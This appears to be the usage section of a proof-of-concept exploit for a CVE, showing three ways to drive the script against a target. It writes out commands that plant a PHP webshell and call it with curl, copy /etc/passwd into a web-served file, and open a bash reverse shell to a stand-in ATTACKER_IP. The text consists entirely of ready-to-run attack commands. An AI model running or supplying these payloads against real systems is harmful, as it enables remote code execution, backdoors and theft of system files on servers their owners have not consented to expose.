Example 1: Create a webshell

bashpython3 cve_2025_69212_poc.py \
  -u http://localhost:8081 \
  -c abc123def456 \
  -cmd 'cd files && echo "<?php system(\$_GET[\"c\"]); ?>" > rce.php'

Then access it:

bashcurl "http://localhost:8081/files/rce.php?c=id"
curl "http://localhost:8081/files/rce.php?c=whoami"

Example 2: Read files

bashpython3 cve_2025_69212_poc.py \
  -u http://localhost:8081 \
  -c abc123def456 \
  -cmd 'cd files && cat /etc/passwd > passwd.txt'

Example 3: Reverse shell

bashpython3 cve_2025_69212_poc.py \
  -u http://localhost:8081 \
  -c abc123def456 \
  -cmd 'cd files && bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1'
